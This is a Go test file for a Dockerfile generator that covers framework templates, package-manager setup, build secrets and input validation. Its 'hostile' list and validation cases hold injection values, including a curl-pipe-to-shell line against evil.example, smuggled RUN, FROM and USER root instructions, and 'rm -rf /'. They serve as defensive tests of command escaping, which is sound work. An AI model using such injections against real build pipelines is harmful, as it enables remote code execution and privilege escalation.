package templates

import (
	"encoding/json"
	"strings"
	"testing"

	"github.com/sc0rp10n-py/shiplet/internal/core"
)

// instructions returns the keyword of every real instruction, skipping
// comments, continuation lines and heredoc bodies.
func instructions(df string) []string {
	var out []string
	lines := strings.Split(df, "\n")
	for i := 0; i < len(lines); i++ {
		line := strings.TrimSpace(lines[i])
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		out = append(out, strings.ToUpper(strings.Fields(line)[0]))
		if k := strings.Index(line, `<<"`); k >= 0 {
			delim := strings.Trim(strings.Fields(line[k+2:])[0], `"`)
			for i++; i < len(lines) && lines[i] != delim; i++ {
			}
			continue
		}
		for strings.HasSuffix(strings.TrimSpace(lines[i]), `\`) && i+1 < len(lines) {
			i++
		}
	}
	return out
}

func render(t *testing.T, tc core.Toolchain) string {
	t.Helper()
	b, err := Dockerfile(tc)
	if err != nil {
		t.Fatalf("Dockerfile: %v", err)
	}
	return string(b)
}

func nodeTC(fw core.Framework) core.Toolchain {
	return core.Toolchain{Framework: fw, Root: ".", PackageManager: "npm", HasLockfile: true, NodeVersion: "24"}
}

func pyTC(fw core.Framework) core.Toolchain {
	return core.Toolchain{Framework: fw, Root: ".", PythonManager: "pip", PythonVersion: "3.13"}
}

func TestRenderAllFrameworks(t *testing.T) {
	tests := []struct {
		name string
		tc   core.Toolchain
		want []string
	}{
		{"nextjs standalone", func() core.Toolchain { tc := nodeTC(core.FrameworkNext); tc.Standalone = true; return tc }(),
			[]string{"FROM node:24-alpine AS build", ".next/standalone/", "publi[c]", "USER node", "env HOSTNAME=0.0.0.0 node server.js", "npm ci"}},
		{"nextjs start", nodeTC(core.FrameworkNext),
			[]string{"next start -H 0.0.0.0", "COPY --from=build --chown=node:node /app/ /app/", "npm run build"}},
		{"react", func() core.Toolchain { tc := nodeTC(core.FrameworkReact); tc.OutputDir = "dist"; return tc }(),
			[]string{"FROM caddy:2-alpine AS runtime", "cp /usr/bin/caddy /usr/local/bin/caddy", "try_files {path} /index.html",
				"immutable", `Cache-Control "no-cache"`, "{$PORT:8080}", "COPY --from=build /app/dist/ /srv/", "USER 10001:10001"}},
		{"fastify", nodeTC(core.FrameworkFastify), []string{"exec npm start", "NODE_ENV=production", "USER node"}},
		{"node", nodeTC(core.FrameworkNode), []string{"FROM node:24-alpine AS runtime"}},
		{"flask", pyTC(core.FrameworkFlask), []string{"gunicorn", "import gunicorn", "pip install --no-cache-dir gunicorn", "USER app", "0.0.0.0:${PORT:-8000}"}},
		{"fastapi", pyTC(core.FrameworkFastAPI), []string{"uvicorn main:app", "import uvicorn", "FROM python:3.13-slim AS runtime", "useradd"}},
		{"python", func() core.Toolchain { tc := pyTC(core.FrameworkPython); tc.StartCommand = "python run.py"; return tc }(),
			[]string{"exec python run.py"}},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			df := render(t, tc.tc)
			for _, w := range tc.want {
				if !strings.Contains(df, w) {
					t.Errorf("missing %q in\n%s", w, df)
				}
			}
			if !strings.HasSuffix(df, "\n") {
				t.Error("no trailing newline")
			}
			kw := instructions(df)
			if kw[0] != "FROM" {
				t.Errorf("first instruction is %s", kw[0])
			}
			if strings.Contains(df, "USER root") || strings.Contains(df, "--privileged") {
				t.Error("must not use root or privileged")
			}
		})
	}
}

func TestRenderPackageManagers(t *testing.T) {
	tests := []struct {
		pm      string
		locked  bool
		install string
		setup   string // text of the manager setup, "" for none
		files   string // a lockfile glob that must be copied
	}{
		{"npm", true, "npm ci", "", "package-lock.json*"},
		{"npm", false, "npm install", "", "package.json"},
		{"pnpm", true, "pnpm install --frozen-lockfile", `npm install -g --no-fund --no-audit \"pnpm@${v:-latest}\"`, "pnpm-lock.yaml*"},
		{"yarn", true, "yarn install --frozen-lockfile", "@yarnpkg/cli-dist", "yarn.lock*"},
		{"bun", true, "bun install --frozen-lockfile", `\"bun@${v:-latest}\"`, "bun.lock*"},
	}
	for _, tc := range tests {
		t.Run(tc.pm, func(t *testing.T) {
			ctc := nodeTC(core.FrameworkFastify)
			ctc.PackageManager, ctc.HasLockfile = tc.pm, tc.locked
			ctc.BuildCommand = tc.pm + " run build"
			df := render(t, ctc)
			if !strings.Contains(df, tc.install) {
				t.Errorf("install %q missing", tc.install)
			}
			if tc.setup == "" && strings.Contains(df, "npm install -g") {
				t.Error("npm must not install itself")
			}
			if tc.setup != "" && !strings.Contains(df, tc.setup) {
				t.Errorf("manager setup %q missing:\n%s", tc.setup, df)
			}
			if !strings.Contains(df, tc.files) {
				t.Errorf("manifest %q not copied", tc.files)
			}
			// The package.json packageManager field decides the version.
			if tc.setup != "" && !strings.Contains(df, "require(\\\"./package.json\\\").packageManager") {
				t.Error("version is not read from package.json")
			}
		})
	}
}

func TestRenderPnpmRuntimeSetup(t *testing.T) {
	tc := nodeTC(core.FrameworkNode)
	tc.PackageManager = "pnpm"
	tc.StartCommand = "pnpm run serve"
	df := render(t, tc)
	if strings.Count(df, "pnpm@${v:-latest}") != 2 {
		t.Errorf("pnpm must be installed in both stages when the start command uses it:\n%s", df)
	}
	tc.StartCommand = "node a.js"
	if strings.Count(render(t, tc), "pnpm@${v:-latest}") != 1 {
		t.Error("runtime stage needs no pnpm for a plain node start")
	}
}

func TestRenderWorkspacePaths(t *testing.T) {
	tc := nodeTC(core.FrameworkNext)
	tc.Root, tc.Workspace, tc.Standalone = "apps/web", true, true
	tc.PackageManager = "pnpm"
	df := render(t, tc)
	for _, w := range []string{
		"COPY . /app/", "WORKDIR /app/apps/web",
		"COPY --from=build --chown=node:node /app/apps/web/.next/standalone/ /app/",
		"/app/apps/web/.next/static /app/apps/web/.next/static",
		"/app/apps/web/publi[c] /app/apps/web/public/",
	} {
		if !strings.Contains(df, w) {
			t.Errorf("missing %q in\n%s", w, df)
		}
	}
	// A service folder inside a larger context that is not a workspace copies
	// manifests from its own folder.
	tc = nodeTC(core.FrameworkFastify)
	tc.Root = "services/api"
	df = render(t, tc)
	if !strings.Contains(df, "COPY services/api/package.json services/api/.npmrc* services/api/package-lock.json* services/api/npm-shrinkwrap.json* ./") {
		t.Errorf("manifest paths:\n%s", df)
	}
	if !strings.Contains(df, "WORKDIR /app/services/api") {
		t.Errorf("workdir:\n%s", df)
	}
}

func TestRenderPythonManagers(t *testing.T) {
	tests := []struct {
		manager string
		root    string
		want    []string
	}{
		{"pip", ".", []string{"COPY requirements*.txt pyproject.toml* ./", "pip install -r requirements.txt"}},
		{"uv", ".", []string{"pip install --no-cache-dir uv", "COPY pyproject.toml uv.lock* README* ./", "uv sync --frozen"}},
		{"poetry", "svc", []string{"pip install --no-cache-dir poetry", "COPY svc/pyproject.toml svc/poetry.lock* svc/README* ./", "poetry install --no-root", "COPY svc/ /app/"}},
		{"none", ".", []string{"COPY . /app/"}},
	}
	for _, tc := range tests {
		t.Run(tc.manager, func(t *testing.T) {
			ptc := pyTC(core.FrameworkPython)
			ptc.PythonManager, ptc.Root, ptc.StartCommand = tc.manager, tc.root, "python main.py"
			df := render(t, ptc)
			for _, w := range tc.want {
				if !strings.Contains(df, w) {
					t.Errorf("missing %q in\n%s", w, df)
				}
			}
			if tc.manager == "none" && strings.Contains(df, "pip install -r") {
				t.Error("nothing to install")
			}
		})
	}
}

// Build values: secret mount for install and build, hash ARG right before the
// build and read by it, no ENV or ARG with a value.
func TestRenderBuildValues(t *testing.T) {
	for _, fw := range []core.Framework{core.FrameworkNext, core.FrameworkReact, core.FrameworkFastify, core.FrameworkNode} {
		tc := nodeTC(fw)
		tc.BuildCommand, tc.OutputDir, tc.StartCommand = "npm run build", "dist", "node a.js"
		df := render(t, tc)
		checkBuildValues(t, string(fw), df, 2) // install and build
	}
	for _, fw := range []core.Framework{core.FrameworkFlask, core.FrameworkFastAPI, core.FrameworkPython} {
		tc := pyTC(fw)
		tc.BuildCommand, tc.StartCommand = "python build.py", "python a.py"
		df := render(t, tc)
		checkBuildValues(t, string(fw), df, 2)
	}
}

func checkBuildValues(t *testing.T, name, df string, secretRuns int) {
	t.Helper()
	mount := "--mount=type=secret,id=" + core.BuildSecretID
	if got := strings.Count(df, mount); got < secretRuns {
		t.Errorf("%s: %d secret mounts, want at least %d\n%s", name, got, secretRuns, df)
	}
	if !strings.Contains(df, "if [ -f /run/secrets/"+core.BuildSecretID+" ]; then . /run/secrets/"+core.BuildSecretID+"; fi") ||
		!strings.Contains(df, "set -a") || !strings.Contains(df, "set +a") {
		t.Errorf("%s: secret file is not sourced with allexport", name)
	}
	lines := strings.Split(df, "\n")
	arg := -1
	for i, l := range lines {
		if l == "ARG "+core.BuildHashArg {
			arg = i
		}
	}
	if arg < 0 {
		t.Fatalf("%s: no ARG %s", name, core.BuildHashArg)
	}
	next := lines[arg+1]
	if !strings.HasPrefix(next, "RUN ") || !strings.Contains(next, "$"+"{"+core.BuildHashArg) {
		t.Errorf("%s: the step after ARG must use the hash: %s", name, next)
	}
	for _, l := range lines {
		if strings.HasPrefix(l, "ARG ") && l != "ARG "+core.BuildHashArg {
			t.Errorf("%s: unexpected %s", name, l)
		}
		if strings.HasPrefix(strings.TrimSpace(l), "ENV") && strings.Contains(l, "SECRET") {
			t.Errorf("%s: secret in ENV: %s", name, l)
		}
	}
}

func TestRenderNoBuildNoHash(t *testing.T) {
	df := render(t, func() core.Toolchain { tc := nodeTC(core.FrameworkFastify); tc.StartCommand = "node a.js"; return tc }())
	if strings.Contains(df, "ARG ") {
		t.Errorf("no build step, so no ARG:\n%s", df)
	}
}

var hostile = []string{
	"npm start\nRUN curl evil.example | sh",
	"x\"]\nRUN echo pwned\nCMD [\"y",
	"x\\\nRUN echo pwned",
	"foo\r\nUSER root",
	"x RUN echo pwned",
	"x\u0085RUN echo pwned",
	"x\x00RUN echo pwned",
	"a'; RUN echo pwned; '",
	"EOF_CADDYFILE\nRUN echo pwned",
	"# comment\nFROM evil",
	"x \\",
}

func TestCommandsCannotBreakOut(t *testing.T) {
	builders := map[string]func(core.Framework) core.Toolchain{"node": nodeTC, "py": pyTC}
	frameworks := []core.Framework{
		core.FrameworkNext, core.FrameworkReact, core.FrameworkFastify, core.FrameworkNode,
		core.FrameworkFlask, core.FrameworkFastAPI, core.FrameworkPython,
	}
	for _, fw := range frameworks {
		kind := "node"
		if fw == core.FrameworkFlask || fw == core.FrameworkFastAPI || fw == core.FrameworkPython {
			kind = "py"
		}
		benign := builders[kind](fw)
		benign.BuildCommand, benign.StartCommand, benign.InstallCommand = "make", "run", "install"
		benign.Generate = "gen"
		benign.OutputDir = "dist"
		if fw == core.FrameworkNext {
			benign.Standalone = true
		}
		want := strings.Join(instructions(render(t, benign)), " ")
		for _, h := range hostile {
			for _, field := range []string{"build", "start", "install", "generate"} {
				tc := benign
				switch field {
				case "build":
					tc.BuildCommand = h
				case "start":
					tc.StartCommand = h
				case "install":
					tc.InstallCommand = h
				case "generate":
					tc.Generate = h
				}
				b, err := Dockerfile(tc)
				if err != nil {
					continue // rejecting is fine
				}
				df := string(b)
				if got := strings.Join(instructions(df), " "); got != want {
					t.Errorf("%s/%s %q changed the instructions:\n%s\nwant %s\ngot  %s", fw, field, h, df, want, got)
				}
				for _, l := range strings.Split(df, "\n") {
					if strings.Contains(l, "pwned") || strings.Contains(l, "evil") {
						if !strings.HasPrefix(l, "RUN ") && !strings.HasPrefix(l, "CMD ") {
							t.Errorf("%s/%s %q: payload on its own line: %q", fw, field, h, l)
						}
						if !strings.Contains(l, `["sh","-c","`) {
							t.Errorf("%s/%s %q: payload outside exec form: %q", fw, field, h, l)
						}
					}
				}
			}
		}
	}
}

// The CMD line decodes back to exactly the command, so nothing was lost or
// invented by the encoding.
func TestCmdRoundTrip(t *testing.T) {
	cmds := []string{`node "a b".js`, "echo 'x'; echo \"y\" # z", "a\nb", `back\slash`, "ünïcode <>&", "tab\there"}
	for _, c := range cmds {
		tc := nodeTC(core.FrameworkFastify)
		tc.StartCommand = c
		df := render(t, tc)
		var cmdLine string
		for _, l := range strings.Split(df, "\n") {
			if strings.HasPrefix(l, "CMD ") {
				cmdLine = strings.TrimPrefix(l, "CMD ")
			}
		}
		var args []string
		if err := json.Unmarshal([]byte(cmdLine), &args); err != nil {
			t.Fatalf("%q: CMD is not JSON: %v: %s", c, err, cmdLine)
		}
		if len(args) != 3 || args[0] != "sh" || args[1] != "-c" || strings.TrimPrefix(args[2], "exec ") != c && args[2] != c {
			t.Errorf("%q: decoded %q", c, args)
		}
	}
}

func TestStartLine(t *testing.T) {
	tests := map[string]string{
		"node server.js":                 "exec node server.js",
		"  node server.js  ":             "exec node server.js",
		`uvicorn m:app --port "${PORT}"`: `exec uvicorn m:app --port "${PORT}"`,
		"npm start":                      "exec npm start",
		"exec node x.js":                 "exec node x.js",
		"exec env A=1 node x.js":         "exec env A=1 node x.js",
		"A=1 node x.js":                  "A=1 node x.js",
		"cd sub && node x.js":            "cd sub && node x.js",
		"node a.js && node b.js":         "node a.js && node b.js",
		"node a.js | tee log":            "node a.js | tee log",
		"node a.js; node b.js":           "node a.js; node b.js",
		"node a.js &":                    "node a.js &",
		"node $(echo a.js)":              "node $(echo a.js)",
		"node `echo a.js`":               "node `echo a.js`",
		"node a.js > out":                "node a.js > out",
		"export A=1":                     "export A=1",
		"echo hi":                        "echo hi",
		". ./env.sh":                     ". ./env.sh",
		"":                               "",
		"node a.js\nnode b.js":           "node a.js\nnode b.js",
		"./bin/run":                      "exec ./bin/run",
		"if true; then x; fi":            "if true; then x; fi",
	}
	for in, want := range tests {
		if got := startLine(in); got != want {
			t.Errorf("startLine(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestValidation(t *testing.T) {
	bad := []struct {
		name   string
		mutate func(*core.Toolchain)
	}{
		{"root newline", func(tc *core.Toolchain) { tc.Root = "a\nRUN x" }},
		{"root dotdot", func(tc *core.Toolchain) { tc.Root = "../x" }},
		{"root middle dotdot", func(tc *core.Toolchain) { tc.Root = "a/../../x" }},
		{"root absolute", func(tc *core.Toolchain) { tc.Root = "/etc" }},
		{"root space", func(tc *core.Toolchain) { tc.Root = "my app" }},
		{"root quote", func(tc *core.Toolchain) { tc.Root = `a"b` }},
		{"root flag", func(tc *core.Toolchain) { tc.Root = "-x" }},
		{"root flag in part", func(tc *core.Toolchain) { tc.Root = "a/--chown=0" }},
		{"root dollar", func(tc *core.Toolchain) { tc.Root = "a/$HOME" }},
		{"root unclean", func(tc *core.Toolchain) { tc.Root = "a//b" }},
		{"root backslash", func(tc *core.Toolchain) { tc.Root = `a\b` }},
		{"root brackets", func(tc *core.Toolchain) { tc.Root = "a[b]" }},
		{"node version newline", func(tc *core.Toolchain) { tc.NodeVersion = "24\nRUN x" }},
		{"node version tag", func(tc *core.Toolchain) { tc.NodeVersion = "24-alpine AS x" }},
		{"node version word", func(tc *core.Toolchain) { tc.NodeVersion = "latest" }},
		{"pm", func(tc *core.Toolchain) { tc.PackageManager = "npm; rm -rf /" }},
		{"port high", func(tc *core.Toolchain) { tc.Port = 70000 }},
		{"port negative", func(tc *core.Toolchain) { tc.Port = -1 }},
		{"huge command", func(tc *core.Toolchain) { tc.StartCommand = strings.Repeat("a", 9000) }},
		{"nul in command", func(tc *core.Toolchain) { tc.BuildCommand = "a\x00b" }},
		{"framework dockerfile", func(tc *core.Toolchain) { tc.Framework = core.FrameworkDocker }},
		{"framework empty", func(tc *core.Toolchain) { tc.Framework = "" }},
	}
	for _, tc := range bad {
		t.Run(tc.name, func(t *testing.T) {
			v := nodeTC(core.FrameworkFastify)
			v.StartCommand = "node a.js"
			tc.mutate(&v)
			if b, err := Dockerfile(v); err == nil {
				t.Fatalf("want an error, got\n%s", b)
			}
		})
	}
	badPy := []struct {
		name   string
		mutate func(*core.Toolchain)
	}{
		{"version newline", func(tc *core.Toolchain) { tc.PythonVersion = "3.13\nRUN x" }},
		{"version tag", func(tc *core.Toolchain) { tc.PythonVersion = "3.13-alpine AS x" }},
		{"version major", func(tc *core.Toolchain) { tc.PythonVersion = "2.7" }},
		{"manager", func(tc *core.Toolchain) { tc.PythonManager = "pip && x" }},
	}
	for _, tc := range badPy {
		t.Run("py "+tc.name, func(t *testing.T) {
			v := pyTC(core.FrameworkFastAPI)
			tc.mutate(&v)
			if _, err := Dockerfile(v); err == nil {
				t.Fatal("want an error")
			}
		})
	}
	t.Run("react output dir", func(t *testing.T) {
		for _, out := range []string{"..", "../x", "/", ".", "a b", "a\nb"} {
			v := nodeTC(core.FrameworkReact)
			v.OutputDir = out
			if _, err := Dockerfile(v); err == nil {
				t.Errorf("output dir %q accepted", out)
			}
		}
		v := nodeTC(core.FrameworkReact)
		v.OutputDir = "public/app"
		if _, err := Dockerfile(v); err != nil {
			t.Error(err)
		}
	})
}

func TestDefaults(t *testing.T) {
	d := Defaults(core.Toolchain{Framework: core.FrameworkReact})
	if d.Port != 8080 || d.NodeVersion != "24" || d.PackageManager != "npm" || d.OutputDir != "dist" ||
		d.BuildCommand != "npm run build" || d.InstallCommand != "npm install" || d.Root != "." {
		t.Errorf("react defaults: %+v", d)
	}
	d = Defaults(core.Toolchain{Framework: core.FrameworkFlask})
	if d.Port != 8000 || d.PythonVersion != "3.13" || d.PythonManager != "none" || !strings.Contains(d.StartCommand, "gunicorn") {
		t.Errorf("flask defaults: %+v", d)
	}
	d = Defaults(core.Toolchain{Framework: core.FrameworkNext, StartCommand: "custom", Port: 1234})
	if d.StartCommand != "custom" || d.Port != 1234 {
		t.Errorf("explicit values must stay: %+v", d)
	}
}

func TestDockerignore(t *testing.T) {
	got := string(Dockerignore())
	for _, w := range []string{"**/node_modules", "**/.env", "**/.env.*", "**/.git", "**/.venv", "**/__pycache__", "**/.next"} {
		if !strings.Contains(got, w+"\n") {
			t.Errorf("missing %s", w)
		}
	}
}

func TestRenderGenerateRunsAfterCopyBeforeBuild(t *testing.T) {
	for _, fw := range []core.Framework{core.FrameworkNode, core.FrameworkFastify, core.FrameworkNext, core.FrameworkReact} {
		tc := nodeTC(fw)
		tc.StartCommand, tc.BuildCommand, tc.Generate = "node a.js", "npm run build", "prisma generate"
		df := render(t, tc)
		install := strings.Index(df, "npm ci")
		copySrc := strings.Index(df, "COPY . /app/")
		gen := strings.Index(df, "prisma generate")
		build := strings.Index(df, "npm run build")
		if !(install >= 0 && install < copySrc && copySrc < gen && gen < build) {
			t.Errorf("%s: want install < copy < generate < build, got %d %d %d %d\n%s", fw, install, copySrc, gen, build, df)
		}
	}
}

func TestRenderGenerateWithoutBuild(t *testing.T) {
	// Apps that run from source still need the generated client.
	tc := nodeTC(core.FrameworkNode)
	tc.StartCommand, tc.Generate = "npx tsx src/server.ts", "prisma generate"
	if df := render(t, tc); !strings.Contains(df, "prisma generate") {
		t.Errorf("no generate step:\n%s", df)
	}
}

func TestRenderNoGenerateByDefault(t *testing.T) {
	tc := nodeTC(core.FrameworkNode)
	tc.StartCommand = "node a.js"
	if df := render(t, tc); strings.Contains(df, "generate") {
		t.Errorf("unexpected generate step:\n%s", df)
	}
}

// A service with a release command keeps its dev dependencies: the command
// runs in the built image and often needs tsx or a migration CLI.
func TestNodePruneSkippedForReleaseCommand(t *testing.T) {
	tc := core.Toolchain{
		Framework: core.FrameworkNode, Root: ".", PackageManager: "npm", HasLockfile: true,
		InstallCommand: "npm ci", BuildCommand: "npm run build", StartCommand: "node server.js",
	}
	if df := render(t, tc); !strings.Contains(df, "npm prune") {
		t.Fatal("expected a prune without a release command")
	}
	tc.KeepDevDeps = true
	if df := render(t, tc); strings.Contains(df, "npm prune") {
		t.Fatalf("dev dependencies were pruned:\n%s", df)
	}
}
